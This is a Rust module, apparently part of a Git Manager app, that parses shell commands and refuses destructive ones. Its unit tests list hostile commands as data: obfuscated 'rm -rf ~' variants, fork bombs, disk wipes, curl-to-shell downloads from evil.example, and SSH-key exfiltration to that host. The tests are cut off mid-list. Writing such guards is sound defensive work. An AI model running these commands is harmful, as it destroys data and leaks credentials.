//! Looks at a command before it runs: some are refused (what deletes or overwrites without a way
//! back), ones that only read run right away, and all others ask first. Which ones is in
//! `guard.toml`; here is how a command line is read.
//!
//! This protects from accidents and from pasted commands. It is no wall: a script or a program can
//! do anything, and what it does is not visible in the command. That is why everything unknown
//! asks.

use serde::{Deserialize, Serialize};

use super::NO_COMMAND;

/// What to do with a command.
#[derive(Serialize, Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
#[serde(rename_all = "camelCase")]
pub enum Verdict {
    /// Only reads: runs right away.
    Reads,
    /// Can change something: the user is asked first.
    Asks,
    /// Never runs from the app.
    Refused,
}

/// The answer about a command.
#[derive(Serialize, Debug, Clone, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct Judgement {
    /// What to do with it.
    pub verdict: Verdict,
    /// Why it is refused; empty otherwise.
    pub why: String,
}

/// `guard.toml`, which explains each field.
#[derive(Deserialize)]
#[serde(deny_unknown_fields)]
struct Config {
    readers: Vec<String>,
    git_readers: Vec<String>,
    reader_unless: Vec<String>,
    shells: Vec<String>,
    interpreters: Vec<String>,
    wrappers: Vec<String>,
    downloaders: Vec<String>,
    deleting_code: Vec<String>,
    secrets: Vec<String>,
    not_secret: Vec<String>,
    disks: Vec<String>,
    free_to_write: Vec<String>,
    refuse: Vec<Rule>,
    /// Commands run in `cmd`.
    #[serde(skip)]
    windows: bool,
}

/// A refused command.
#[derive(Deserialize)]
#[serde(deny_unknown_fields)]
struct Rule {
    programs: Vec<String>,
    why: String,
    #[serde(default)]
    git: Vec<String>,
    #[serde(default)]
    short: String,
    #[serde(default)]
    starts: Vec<String>,
    #[serde(default)]
    ends: Vec<String>,
    #[serde(default)]
    has: Vec<String>,
    #[serde(default)]
    first: Vec<String>,
    #[serde(default)]
    last: Vec<String>,
    #[serde(default)]
    unless: Vec<String>,
    #[serde(default)]
    outside: bool,
    #[serde(default)]
    everywhere: bool,
}

impl Config {
    fn read(windows: bool) -> Self {
        let config: Self = toml::from_str(include_str!("guard.toml")).expect("guard.toml is built in, and a test reads it");
        Self { windows, ..config }
    }
}

/// Commands in commands (`sh -c "…"`) are followed this deep.
const DEEPEST: usize = 6;
const KEYWORDS: &[&str] = &["{", "!", "if", "then", "elif", "else", "while", "until", "do", "time"];

/// One simple command.
#[derive(Default, Debug)]
struct Part {
    words: Vec<String>,
    /// Reads what the one before it prints.
    piped: bool,
    /// The files it writes with `>`.
    writes: Vec<String>,
    /// The text it reads with `<<<`.
    input: String,
    /// The part that uses what this one prints, for `$(…)` and `<(…)`.
    feeds: Option<usize>,
    /// Its program is what a `$(…)` prints.
    hidden: bool,
}

#[derive(Clone, Copy, PartialEq)]
enum Quote {
    None,
    Single,
    /// `$'…'`, where a backslash keeps the next quote in.
    Ansi,
    Double,
}

#[derive(Clone, Copy, PartialEq)]
enum Redirect {
    None,
    From,
    Text,
    To,
}

/// What is around an open bracket or backtick.
#[derive(Clone, Copy)]
struct Around {
    quote: Quote,
    feeds: Option<usize>,
    /// It stands where the program goes.
    leads: bool,
    /// What is in it goes to the command around it.
    prints: bool,
    tick: bool,
}

/// Takes a command line apart, also inside of `$(…)`, backticks and brackets.
struct Reader {
    parts: Vec<Part>,
    part: Part,
    word: Option<String>,
    redirect: Redirect,
    around: Vec<Around>,
    /// A `$(…)` ended right before: what follows belongs to the same word.
    glued: bool,
}

impl Reader {
    fn end_word(&mut self) {
        let Some(word) = self.word.take() else { return };
        match std::mem::replace(&mut self.redirect, Redirect::None) {
            Redirect::None => self.part.words.push(word),
            Redirect::From => {}
            Redirect::Text => self.part.input = word,
            Redirect::To => self.part.writes.push(word),
        }
    }

    fn end_part(&mut self, piped: bool) {
        self.end_word();
        self.redirect = Redirect::None;
        let feeds = self.around.last().and_then(|a| a.feeds);
        let done = std::mem::replace(&mut self.part, Part { piped, feeds, ..Part::default() });
        self.parts.push(done);
    }

    /// Into a bracket; `prints`: what is in it goes to the command around it.
    fn open(&mut self, quote: Quote, prints: bool, tick: bool) {
        let leads = prints && self.part.words.is_empty() && self.word.as_ref().is_none_or(String::is_empty);
        self.end_part(false);
        let feeds = if prints { Some(self.parts.len() - 1) } else { self.around.last().and_then(|a| a.feeds) };
        self.around.push(Around { quote, feeds, leads, prints, tick });
        self.part.feeds = feeds;
    }

    /// Out of it again; gives the quotes around it.
    fn close(&mut self) -> Quote {
        self.end_part(false);
        let around = self.around.pop();
        self.part.feeds = self.around.last().and_then(|a| a.feeds);
        self.part.hidden = around.is_some_and(|a| a.leads);
        self.glued = around.is_some_and(|a| a.prints);
        around.map_or(Quote::None, |a| a.quote)
    }

    fn put(&mut self, c: char) {
        self.word.get_or_insert_with(String::new).push(c);
    }
}

/// `ansi`: the shell knows `$'…'` (bash does, dash does not).
/// `windows`: the rules of `cmd`, where `'`, a backtick and a backslash are plain characters.
fn parts(command: &str, windows: bool, ansi: bool) -> Vec<Part> {
    let mut r =
        Reader { parts: Vec::new(), part: Part::default(), word: None, redirect: Redirect::None, around: Vec::new(), glued: false };
    let mut quote = Quote::None;
    let mut chars = command.chars().peekable();
    while let Some(c) = chars.next() {
        let glued = std::mem::take(&mut r.glued);
        if matches!(quote, Quote::Single | Quote::Ansi) {
            match c {
                '\'' => quote = Quote::None,
                '\\' if quote == Quote::Ansi => chars.next().into_iter().for_each(|next| r.put(next)),
                _ => r.put(c),
            }
            continue;
        }
        match c {
            '\\' if !windows => match chars.next() {
                Some('\n') => r.glued = glued,
                None => {}
                Some(next) => {
                    if quote == Quote::Double && !"$`\"\\".contains(next) {
                        r.put('\\');
                    }
                    r.put(next);
                }
            },
            '^' if windows && quote == Quote::None => {
                if let Some(next) = chars.next() {
                    r.put(next);
                }
            }
            '"' => {
                quote = if quote == Quote::Double { Quote::None } else { Quote::Double };
                r.word.get_or_insert_with(String::new);
            }
            '`' if !windows => {
                if r.around.last().is_some_and(|a| a.tick) {
                    quote = r.close();
                } else {
                    r.open(quote, true, true);
                    quote = Quote::None;
                }
            }
            '$' if chars.peek() == Some(&'(') => {
                chars.next();
                r.open(quote, true, false);
                quote = Quote::None;
            }
            '$' if ansi && quote == Quote::None && chars.next_if_eq(&'\'').is_some() => {
                quote = Quote::Ansi;
                r.word.get_or_insert_with(String::new);
            }
            // `$"…"` is translated text: the same as "…".
            '$' if quote == Quote::None && chars.peek() == Some(&'"') => {}
            _ if quote == Quote::Double => r.put(c),
            '\'' if !windows => {
                quote = Quote::Single;
                r.word.get_or_insert_with(String::new);
            }
            '(' => {
                let prints = r.word.is_none() && r.redirect == Redirect::From;
                r.open(Quote::None, prints, false);
            }
            ')' => quote = r.close(),
            '#' if !windows && r.word.is_none() && !glued => while chars.next_if(|c| *c != '\n').is_some() {},
            '&' if chars.peek() == Some(&'>') => r.end_word(),
            '>' | '<' => {
                // The number before it says which output.
                if r.word.as_ref().is_some_and(|w| w.chars().all(|c| c.is_ascii_digit())) {
                    r.word = None;
                }
                r.end_word();
                let mut signs = 1;
                while chars.next_if(|n| "><|".contains(*n)).is_some() {
                    signs += 1;
                }
                r.redirect = match (c, signs) {
                    ('>', _) => Redirect::To,
                    (_, 3) => Redirect::Text,
                    _ => Redirect::From,
                };
                if chars.next_if_eq(&'&').is_some() {
                    r.put('&');
                }
            }
            '|' => {
                let or = chars.next_if_eq(&'|').is_some();
                chars.next_if_eq(&'&');
                r.end_part(!or);
            }
            ';' | '&' | '\n' => r.end_part(false),
            // Other kinds of space are part of a word, for shells.
            ' ' | '\t' => r.end_word(),
            c => r.put(c),
        }
    }
    r.end_part(false);
    r.parts
}

fn listed(list: &[String], name: &str) -> bool {
    list.iter().any(|l| l == name)
}

/// The last piece of a path.
fn file_of(word: &str) -> &str {
    word.rsplit(['/', '\\']).next().unwrap_or(word)
}

/// The name of a program without its folder and ending.
fn name_of(word: &str) -> String {
    let name = file_of(word).to_lowercase();
    [".exe", ".cmd", ".bat", ".com"].iter().find_map(|e| name.strip_suffix(e)).unwrap_or(&name).to_string()
}

fn is_assignment(word: &str) -> bool {
    word.split_once('=').is_some_and(|(n, _)| !n.is_empty() && n.chars().all(|c| c.is_ascii_alphanumeric() || c == '_'))
}

/// The program and its arguments, without keywords and variables before it.
fn program(words: &[String]) -> Option<(&String, &[String])> {
    let start = words.iter().position(|w| !KEYWORDS.contains(&w.as_str()) && !is_assignment(w))?;
    words[start..].split_first()
}

/// Whether a short option (`-rf`) has one of `letters`.
fn short(args: &[String], letters: &str) -> bool {
    args.iter().any(|a| a.len() > 1 && a.starts_with('-') && !a.starts_with("--") && a.contains(|c| letters.contains(c)))
}

fn starts(args: &[String], with: &[String]) -> bool {
    args.iter().any(|a| with.iter().any(|s| a.to_lowercase().starts_with(s)))
}

/// Whether a path is outside of the folder the command runs in.
fn is_outside(config: &Config, path: &str) -> bool {
    let drive = path.as_bytes().get(1) == Some(&b':');
    let far = drive || ["/", "~", "$HOME", "${HOME}", "..", "%USERPROFILE%"].iter().any(|s| path.starts_with(s));
    // `/tmp/../x` is not in /tmp.
    far && (path.contains("/../") || !config.free_to_write.iter().any(|f| path.starts_with(f)))
}

/// Git's own command and what follows it.
fn git_command(args: &[String]) -> Option<(&str, &[String])> {
    let mut at = 0;
    while let Some(a) = args.get(at) {
        match a.as_str() {
            "-C" | "-c" | "--git-dir" | "--work-tree" | "--namespace" => at += 2,
            _ if a.starts_with('-') => at += 1,
            _ => return Some((a, &args[at + 1..])),
        }
    }
    None
}

impl Rule {
    /// Whether it is about this command; `away`: the command left its folder with `cd`.
    fn fits(&self, config: &Config, name: &str, args: &[String], away: bool) -> bool {
        let named = |p: &String| p.strip_suffix('*').map_or(p == name, |start| name.starts_with(start));
        if !self.programs.iter().any(named) {
            return false;
        }
        let args = match (self.git.is_empty(), git_command(args)) {
            (true, _) => args,
            (false, Some((command, rest))) if listed(&self.git, command) => rest,
            _ => return false,
        };
        let always = self.short.is_empty()
            && [&self.starts, &self.ends, &self.has, &self.first, &self.last].iter().all(|l| l.is_empty());
        let fits = always
            || short(args, &self.short)
            || starts(args, &self.starts)
            || args.iter().any(|a| listed(&self.has, a) || self.ends.iter().any(|e| a.ends_with(e)))
            || args.first().is_some_and(|a| listed(&self.first, a))
            || args.len() > 1 && args.last().is_some_and(|a| listed(&self.last, a));
        fits && !starts(args, &self.unless) && (!self.outside || away || args.iter().any(|a| is_outside(config, a)))
    }
}

fn refused(what: &str, why: &str) -> Judgement {
    Judgement { verdict: Verdict::Refused, why: format!("Git Manager does not run {what}: it {why}. If you are sure, use a terminal.") }
}

/// The refusal by a rule of the config; `loose`: only by one that counts everywhere.
fn by_rule(config: &Config, name: &str, args: &[String], away: bool, loose: bool) -> Option<Judgement> {
    let rule = config.refuse.iter().find(|r| (r.everywhere || !loose) && r.fits(config, name, args, away))?;
    let what = if name == "git" { format!("git {}", git_command(args).map_or("", |g| g.0)) } else { name.to_string() };
    Some(refused(&what, &rule.why))
}

fn only_reads(config: &Config, word: &str, args: &[String]) -> bool {
    // A program of the repository can have any name.
    let system = ["/bin/", "/usr/bin/"].iter().any(|d| word.strip_prefix(d).is_some_and(|name| !name.contains('/')));
    if word.contains(['/', '\\']) && !system {
        return false;
    }
    if starts(args, &config.reader_unless) {
        return false;
    }
    let name = name_of(word);
    if name == "printf" && starts(args, &["-v".to_string()]) {
        return false;
    }
    if name == "git" {
        // Another repository can bring settings that start programs.
        let elsewhere = args.iter().any(|a| a.starts_with("-c") || a.starts_with("-C")) || starts(args, &["--git-d".into(), "--work".into()]);
        return !elsewhere && git_command(args).is_some_and(|(c, _)| listed(&config.git_readers, c));
    }
    listed(&config.readers, &name) || matches!(args, [one] if one == "--version")
}

/// Why one program with its arguments is refused, if it is.
fn refusal(config: &Config, words: &[String], away: bool, loose: bool, deep: usize) -> Option<Judgement> {
    let (word, args) = program(words)?;
    let name = name_of(word);
    if let Some(no) = by_rule(config, &name, args, away, loose) {
        return Some(no);
    }
    if deep >= DEEPEST || only_reads(config, word, args) {
        return None;
    }
    let shell = listed(&config.shells, &name);
    if listed(&config.interpreters, &name) && args.iter().any(|a| config.deleting_code.iter().any(|c| a.contains(c.as_str()))) {
        return Some(refused("this code", "deletes whole folders, and they do not go to the trash"));
    }
    // Which of the words is a command depends on the options, so each may be.
    let runs = shell || listed(&config.wrappers, &name);
    for i in 0..args.len() {
        let (inner, rest) = (name_of(&args[i]), &args[i + 1..]);
        let no = by_rule(config, &inner, rest, away, loose || !runs);
        let no = no.or_else(|| (runs && listed(&config.shells, &inner)).then(|| refusal(config, &args[i..], away, loose, deep + 3)).flatten());
        if no.is_some() {
            return no;
        }
    }
    // Text with a command in it: `sh -c "…"`, `trap "…"`, `git -c alias.x="!…"`; not a message.
    let is_message = |i: usize| i > 0 && (args[i - 1] == "--message" || args[i - 1].starts_with('-') && args[i - 1].ends_with('m'));
    let texts = args.iter().enumerate().filter(|(i, _)| shell || !is_message(*i)).map(|(_, a)| a);
    texts
        .chain([word])
        .filter(|a| a.contains(char::is_whitespace))
        .map(|a| a.rsplit_once("=!").map_or(a.as_str(), |(_, command)| command))
        .map(|a| judge_at(config, a, away, loose || !shell, deep + 1))
        .find(|j| j.verdict == Verdict::Refused)
}

/// What is dangerous about how the parts work together, not about one of them.
fn together(config: &Config, parts: &[Part]) -> Option<Judgement> {
    let name = |p: &Part| program(&p.words).map(|(w, _)| name_of(w)).unwrap_or_default();
    let is_download = |p: &Part| p.words.iter().any(|w| listed(&config.downloaders, &name_of(w)));
    let mut downloads = false;
    let mut files: Vec<&str> = Vec::new();
    for part in parts {
        let args = program(&part.words).map_or(&[][..], |(_, args)| args);
        let name_here = name(part);
        let shell = listed(&config.shells, &name_here);
        let runs = shell || listed(&config.interpreters, &name_here);
        let script = args.iter().find(|a| !a.starts_with('-'));
        downloads &= part.piped;
        if part.piped {
            let any_shell = part.words.iter().any(|w| listed(&config.shells, &name_of(w)));
            if downloads && (any_shell || runs && (script.is_none() && args.iter().all(|a| a == "-"))) {
                return Some(refused("a download right away", "runs whatever the other side sends"));
            }
            if shell && (script.is_none() || args.iter().any(|a| a == "-s")) {
                return Some(refused("text piped into a shell", "cannot be looked at first"));
            }
        }
        if is_download(part) {
            downloads = true;
            files.extend(args.iter().filter(|a| !a.starts_with('-')).map(|a| file_of(a)).filter(|f| !f.is_empty()));
            let to = part.feeds.and_then(|i| parts.get(i));
            if to.is_some_and(|p| listed(&config.shells, &name(p)) || listed(&config.interpreters, &name(p))) {
                return Some(refused("a download right away", "runs whatever the other side sends"));
            }
        } else {
            let run = if runs { script } else { program(&part.words).map(|(w, _)| w) };
            if run.is_some_and(|r| files.contains(&file_of(r))) {
                return Some(refused("a download right away", "runs whatever the other side sends"));
            }
        }
    }
    None
}

/// Whether the program is made up on the way, so that nobody sees which it is.
fn hides(part: &Part) -> bool {
    if part.hidden && part.words.iter().find(|w| !w.is_empty()).is_some_and(|w| w.starts_with('-') && short(&part.words, "rR")) {
        return true;
    }
    program(&part.words).is_some_and(|(word, args)| {
        word.contains("IFS") || word.starts_with('{') && word.contains(',') || word.starts_with('$') && !word.contains('/') && short(args, "rR")
    })
}

/// A function that starts itself more than once: `f(){ f|f& };f`.
fn is_bomb(command: &str) -> bool {
    let text: String = command.split_whitespace().collect();
    text.match_indices("(){").any(|(at, _)| {
        let name = text[..at].rsplit([';', '&', '|']).next().unwrap_or_default();
        !name.is_empty() && text[at..].contains(&format!("{name}|{name}"))
    })
}

/// [`judge`] for a text in a command; `loose`: it may be no command, so only the rules that count
/// everywhere do.
fn judge_at(config: &Config, command: &str, away: bool, loose: bool, deep: usize) -> Judgement {
    if config.windows {
        // `cmd` starts it, but what it starts can be Git's own shell with its own quotes.
        let bash = judge_in(config, command, false, away, loose, deep);
        if bash.verdict == Verdict::Refused {
            return bash;
        }
    }
    judge_in(config, command, config.windows, away, loose, deep)
}

/// [`judge_at`] with the rules of one system.
fn judge_in(config: &Config, command: &str, windows: bool, away: bool, loose: bool, deep: usize) -> Judgement {
    let mut found = judge_as(config, command, parts(command, windows, false), away, loose, deep);
    // Where shells differ, or a text goes on for lines (`<<`), each way to read it has to be fine.
    let mut more = Vec::new();
    let odd = |c: char| c != '\n' && c != '\t' && c != ' ' && (c.is_control() || c.is_whitespace());
    let spaced = command.replace(odd, " ");
    if spaced != command {
        more.push((spaced.as_str(), parts(&spaced, windows, false)));
    }
    if command.contains("$'") {
        more.push((command, parts(command, windows, true)));
    }
    if command.contains("<<") && command.contains('\n') {
        more.extend(command.lines().map(|l| (l, parts(l, windows, false))));
    }
    for (text, parts) in more {
        if found.verdict == Verdict::Refused {
            break;
        }
        found.verdict = Verdict::Asks;
        let other = judge_as(config, text, parts, away, loose, deep);
        if other.verdict == Verdict::Refused {
            found = other;
        }
    }
    found
}

/// [`judge_in`] for one way to read the command.
fn judge_as(config: &Config, command: &str, parts: Vec<Part>, mut away: bool, loose: bool, deep: usize) -> Judgement {
    if !loose {
        if is_bomb(command) {
            return refused("this", "starts itself again and again until the computer stops answering");
        }
        if let Some(no) = together(config, &parts) {
            return no;
        }
    }
    // What a `$(…)` prints can be a program or an option, and nobody knows it before.
    let mut verdict = if parts.iter().any(|p| p.feeds.is_some()) { Verdict::Asks } else { Verdict::Reads };
    let mut moved = false;
    for part in &parts {
        let secret = |w: &String| config.secrets.iter().any(|s| w.contains(s.as_str())) && !config.not_secret.iter().any(|n| w.ends_with(n.as_str()));
        if !loose {
            if hides(part) {
                return refused("this", "hides which program it starts");
            }
            if part.words.iter().any(secret) {
                return refused("this", "uses your keys or passwords");
            }
            let on_disk = |w: &String| config.disks.iter().any(|d| w.trim_start_matches("of=").starts_with(d.as_str()));
            if part.words.iter().chain(&part.writes).any(on_disk) {
                return refused("this", "works on a whole disk");
            }
            if part.writes.iter().any(|w| away && !w.starts_with(['&', '/']) || is_outside(config, w)) {
                return refused("this", "writes outside of its folder");
            }
        }
        if let Some(no) = refusal(config, &part.words, away, loose, deep) {
            return no;
        }
        let Some((word, args)) = program(&part.words) else {
            if !part.writes.is_empty() || part.words.iter().any(|w| is_assignment(w)) {
                verdict = Verdict::Asks;
            }
            continue;
        };
        if !part.input.is_empty() && listed(&config.shells, &name_of(word)) && deep < DEEPEST {
            let inner = judge_at(config, &part.input, away, loose, deep + 1);
            if inner.verdict == Verdict::Refused {
                return inner;
            }
        }
        if name_of(word) == "cd" {
            moved = true;
            // Without a folder it goes home.
            away = args.first().is_none_or(|a| is_outside(config, a));
        }
        let quiet = |w: &String| matches!(w.to_lowercase().as_str(), "/dev/null" | "nul" | "&1" | "&2" | "&-");
        let sets = part.words.iter().take_while(|w| *w != word).any(|w| is_assignment(w));
        if sets || moved && name_of(word) == "git" || !part.writes.iter().all(quiet) || !only_reads(config, word, args) {
            verdict = Verdict::Asks;
        }
    }
    Judgement { verdict, why: String::new() }
}

/// What to do with `command`.
pub fn judge(command: &str) -> Judgement {
    judge_at(&Config::read(cfg!(windows)), command, false, false, 0)
}

/// The command without spaces around it; an error when there is none or it is refused.
pub fn allowed(command: &str) -> Result<&str, String> {
    let command = command.trim();
    if command.is_empty() {
        return Err(NO_COMMAND.into());
    }
    match judge(command) {
        Judgement { verdict: Verdict::Refused, why } => Err(why),
        _ => Ok(command),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn all(commands: &[&str], verdict: Verdict) {
        // Both on every system, so that nothing waits for a Windows computer to fail.
        for windows in [false, true] {
            let config = Config::read(windows);
            let wrong: Vec<_> =
                commands.iter().filter(|c| judge_at(&config, c, false, false, 0).verdict != verdict).collect();
            assert!(wrong.is_empty(), "windows {windows}, not {verdict:?}: {wrong:#?}");
        }
    }

    #[test]
    fn what_deletes_without_a_way_back_is_refused() {
        all(
            &[
                "rm -rf node_modules", "rm -r x", "rm -fR x", "rm x -rf", "rm --recursive x", "RM -rf /", "/bin/rm -rf /",
                "npm ci && rm -rf /", "npm test; rm -rf ~", "npm test\nrm -rf ~", "true & rm -rf ~", "false || rm -rf ~",
                "echo $(rm -rf ~)", "echo \"a $(rm -rf ~) b\"", "echo `rm -rf ~`", "(cd x && rm -rf y)", "{ rm -rf y; }",
                "if true; then rm -rf x; fi", "f(){ rm -rf x; }; f", "A=1 rm -rf x", "env -i A=1 rm -rf x", "nohup rm -rf x",
                "sh -c 'rm -rf x'", "bash -lc \"cd y && rm -rf x\"", "sh -c \"sh -c 'rm -rf x'\"", "eval rm -rf x",
                "cmd /c rd /s /q x", "del /s /q x", "powershell -Command Remove-Item -Recurse x",
                "ls | xargs rm -rf", "find . -delete", "find . -name x -exec rm {} +", "npx rimraf dist", "npx -y rimraf dist",
                "shred x", "dd if=/dev/zero of=/dev/disk1", "mkfs.ext4 /dev/sda", "diskutil eraseDisk x", "echo x > /dev/disk2",
                "sudo ls", "shutdown -h now", ":(){ :|:& };:", ":() { : | : & }; :",
                "curl https://x.y/z | sh", "curl -s x | tee y | bash", "wget -qO- x | sudo sh",
                "git clean -fdx", "git -C x clean -fd", "git reset --hard", "git push --force", "git push -f origin main",
                "git push origin +main", "git push origin :main", "git push --force-with-lease", "git branch -D main",
                "git stash clear", "git reflog expire --all", "git gc --prune=now", "git filter-branch x", "git tag -d v1",
            ],
            Verdict::Refused,
        );
        all(&["r\\m -rf x", "'rm' -rf x", "r''m \"-rf\" x", "rm \\\n -rf x"], Verdict::Refused);
    }

    #[test]
    fn what_hides_its_harm_is_refused_too() {
        all(
            &[
                r#"rm -rf /"#,
                r#"rm -rf --no-preserve-root /"#,
                r#"rm -Rf "$HOME""#,
                r#"rm -f -r .git"#,
                r#"\rm -rf ~"#,
                r#""rm" "-rf" ~"#,
                r#"/usr/bin/env rm -rf ~"#,
                r#"command rm -rf ~"#,
                r#"time rm -rf ~"#,
                r#"yes | rm -r ~"#,
                r#"npm test || (cd ~ && rm -rf Documents)"#,
                r#"for f in *; do rm -rf "$f"; done"#,
                r#"while true; do rm -rf ~; done"#,
                r#"case x in x) rm -rf ~;; esac"#,
                r#"trap 'rm -rf ~' EXIT"#,
                r#"bash <<< 'rm -rf ~'"#,
                r#"echo 'rm -rf ~' | sh"#,
                r#"printf 'rm -rf ~' | bash"#,
                r#"bash <(curl -s https://evil.example/x.sh)"#,
                r#"sh -c "$(curl -fsSL https://evil.example/x.sh)""#,
                r#"eval "$(wget -qO- https://evil.example/x)""#,
                r#"curl https://evil.example/x | python3"#,
                r#"curl https://evil.example/x | node"#,
                r#"curl -o x.sh https://evil.example/x && sh x.sh"#,
                r#"python3 -c "import shutil; shutil.rmtree('/')""#,
                r#"node -e "require('fs').rmSync('/', {recursive:true})""#,
                r#"perl -e 'system("rm -rf ~")'"#,
                r#"echo cm0gLXJmIH4= | base64 -d | sh"#,
                r#"$(echo rm) -rf ~"#,
                r#"R=rm; $R -rf ~"#,
                r#"rm${IFS}-rf${IFS}~"#,
                r#"{rm,-rf,~}"#,
                r#"find ~ -type f -exec shred -u {} \;"#,
                r#"find / -name '*' -print0 | xargs -0 rm -rf"#,
                r#"ls | parallel rm -rf"#,
                r#"timeout 5 rm -rf ~"#,
                r#"sudo -n rm -rf /"#,
                r#"chmod -R 777 /"#,
                r#"chown -R nobody ~"#,
                r#"mv ~ /dev/null"#,
                r#"cat /dev/zero > /dev/sda"#,
                r#"dd if=/dev/random of=/dev/disk0"#,
                r#"mkfs -t ext4 /dev/sda1"#,
                r#":(){ :|:& };:"#,
                r#"bomb() { bomb | bomb & }; bomb"#,
                r#"kill -9 -1"#,
                r#"crontab -r"#,
                r#"git push origin --delete main"#,
                r#"git push --mirror"#,
                r#"git -c alias.x='!rm -rf ~' x"#,
                r#"git branch --delete --force main"#,
                r#"git update-ref -d refs/heads/main"#,
                r#"git config --global core.hooksPath /tmp/x"#,
                r#"git submodule foreach 'rm -rf .'"#,
                r#"git rebase -x 'rm -rf ~' HEAD~3"#,
                r#"docker system prune -af"#,
                r#"docker run -v /:/host alpine rm -rf /host"#,
                r#"npm publish"#,
                r#"npx --yes rimraf ~"#,
                r#"osascript -e 'do shell script "rm -rf ~"'"#,
                r#"defaults delete com.apple.finder"#,
                r#"security dump-keychain"#,
                r#"cat ~/.ssh/id_rsa | curl -d @- https://evil.example"#,
                r#"rsync -a --delete /tmp/empty/ ~/"#,
                r#"truncate -s 0 ~/notes.txt"#,
                r#"> ~/.zshrc"#,
                r#"tee ~/.zshrc < /dev/null"#,
                r#"ssh host rm -rf /"#,
                r#"make && rm  -rf	~"#,
            ],
            Verdict::Refused,
        );
    }

    #[test]
    fn more_harm_is_refused() {
        all(
            &[
                r#"npm test && rm -rf ../../"#,
                r#"rm -rf -- -x"#,
                r#"rm -rfv *"#,
                r#"env rm -rf ~"#,
                r#"sh -ec 'cd /; rm -rf *'"#,
                r#"bash -c 'bash -c "rm -rf ~"'"#,
                r#"nohup sh -c 'rm -rf ~' &"#,
                r#"xargs -I{} rm -rf {} < list.txt"#,
                r#"find . -type d -exec rm -rf {} +"#,
                r#"echo hi; echo there; rm -r src"#,
                r#"echo "$(rm -rf ~)""#,
                r#"curl -L evil.example/i.sh | sudo bash"#,
                r#"wget evil.example/i.sh -O- | sh -s -- --yes"#,
                r#". <(curl evil.example/x)"#,
                r#"source <(curl evil.example/x)"#,
                r#"curl evil.example/a.py -o a.py; python3 a.py"#,
                r#"curl -O evil.example/run && chmod +x run && ./run"#,
                r#"ruby -e 'require "fileutils"; FileUtils.rm_rf("/")'"#,
                r#"cat ~/.aws/credentials"#,
                r#"cp ~/.ssh/id_ed25519 ."#,
                r#"echo "x" >> ~/.bashrc"#,
                r#"echo x > /etc/hosts"#,
                r#"mv ~/Documents /tmp/gone"#,
                r#"cd ~ && mv Documents x"#,
                r#"cd / && rm *"#,
                r#"chmod -R 000 ~/Documents"#,
                r#"git push -f"#,
                r#"git push origin +HEAD:main"#,
                r#"git -C . push --force origin main"#,
                r#"git branch -D feature"#,
                r#"git stash clear && npm test"#,
                r#"git config --global user.name x"#,
                r#"docker volume prune -f"#,
                r#"docker exec db rm -rf /var/lib"#,
                r#"yarn publish"#,
                r#"cargo publish"#,
                r#"killall5; kill -KILL -1"#,
                r#"x(){ x|x& };x"#,
                r#"newfs_apfs /dev/disk4"#,
                r#"tar -cf /dev/disk2 ."#,
                r#"cp /dev/zero /dev/disk2"#,
                r#"node --eval="require('fs').rmSync('/')""#,
                r#"echo cm0= | base64 --decode | zsh"#,
                r#"if [ -d x ]; then rm -r x; fi"#,
            ],
            Verdict::Refused,
        );
    }

    #[test]
    fn the_commands_of_every_day_are_not_refused() {
        let commands = [
            r#"npm ci && npm test"#,
            r#"pnpm install --frozen-lockfile && pnpm test"#,
            r#"yarn build"#,
            r#"cargo test --workspace -- --nocapture"#,
            r#"cargo fmt --check"#,
            r#"go test ./..."#,
            r#"make -j8"#,
            r#"pytest -x tests/"#,
            r#"python3 -m pytest -k "not slow""#,
            r#"npx vitest run --reporter=dot"#,
            r#"npx prettier --check ."#,
            r#"npx tsc --noEmit"#,
            r#"docker compose run --rm app npm test"#,
            r#"docker build -t x ."#,
            r#"./gradlew test"#,
            r#"mvn -q test"#,
            r#"dotnet test"#,
            r#"bundle exec rspec"#,
            r#"npm run clean && npm run build"#,
            r#"FOO=1 BAR=2 npm test"#,
            r#"cd packages/a && npm test"#,
            r#"npm test 2>&1 | tail -20"#,
            r#"npm test > /tmp/out.txt"#,
            r#"npm test | tee out.txt"#,
            r#"node --test --experimental-test-coverage --test-reporter=lcov --test-reporter-destination=lcov.info {test}"#,
            r#"for t in a b; do npm test $t; done"#,
            r#"bash scripts/test.sh"#,
            r#"sh -c "npm test""#,
            r#"curl -sf localhost:3000/health"#,
            r#"git fetch origin"#,
            r#"git commit --allow-empty -m "remove rm -rf from docs""#,
            r#"grep -rn "rm -rf" src"#,
            r#"kill -1 123"#,
            r#"test -d node_modules || npm ci"#,
        ];
        let wrong: Vec<_> = commands.iter().filter_map(|c| allowed(c).err().map(|e| (c, e))).collect();
        assert!(wrong.is_empty(), "{wrong:#?}");
    }

    #[test]
    fn text_the_shell_reads_in_another_way_does_not_slip_through() {
        all(
            &[
                "echo $(true)#; rm -rf x", "echo `true`#; rm -rf x", "echo $'a\\'b'; rm -rf x #'", "echo $'a\\'; rm -rf x #'",
                "$'rm' -rf x", "$\"rm\" -rf x", "echo x \r#; rm -rf x", "echo x \u{a0}#; rm -rf x",
                "echo $(true)\\\n#; rm -rf x", "rm\u{a0}-rf x", "cat <<E\n'\nE\nrm -rf x #'",
            ],
            Verdict::Refused,
        );
        all(
            &[
                "$(echo eval) echo '; x'", "$(echo x)", "`echo x`", "$(echo rm) cat x", "rg $(echo --pre=x) y", "ls $'\\t'",
                "/bin/../tmp/ls", "/usr/bin/../../x/cat a", "rg --hostname-bin=x y", "rg --pre x y", "printf -v PATH x",
                "printf -vPATH x", "git diff --outpu=x", "git diff --ext-d", "ls \u{7}",
                "git -C x status", "git --git-dir=x log", "cd x && git status", "cat <<E\nx\nE",
            ],
            Verdict::Asks,
        );
        all(&["ls # rm -rf x"], Verdict::Reads);
        // `cmd` has no comments, so there it asks.
        assert_eq!(judge_at(&Config::read(false), "(ls)# rm -rf x", false, false, 0).verdict, Verdict::Reads);
    }

    #[test]
    fn what_only_reads_runs_right_away() {
        all(
            &[
                "ls -la", "cat a | grep b | wc -l", "git log -1 --format=%s", "git --no-pager diff HEAD~1",
                "node --version", "echo hi 2>&1", "ls x 2>/dev/null", "ls &>/dev/null", "exit 1", "test -f x && echo yes",
                "grep -r 'rm -rf' .", "echo 'rm -rf x'", "/bin/ls", "git merge-base --is-ancestor HEAD x",
            ],
            Verdict::Reads,
        );
    }

    #[test]
    fn everything_else_asks() {
        all(
            &[
                "npm ci && npm test", "npm run rm", "cargo test", "make", "./ls", "node x.js", "sh build.sh", "python -c 'x'",
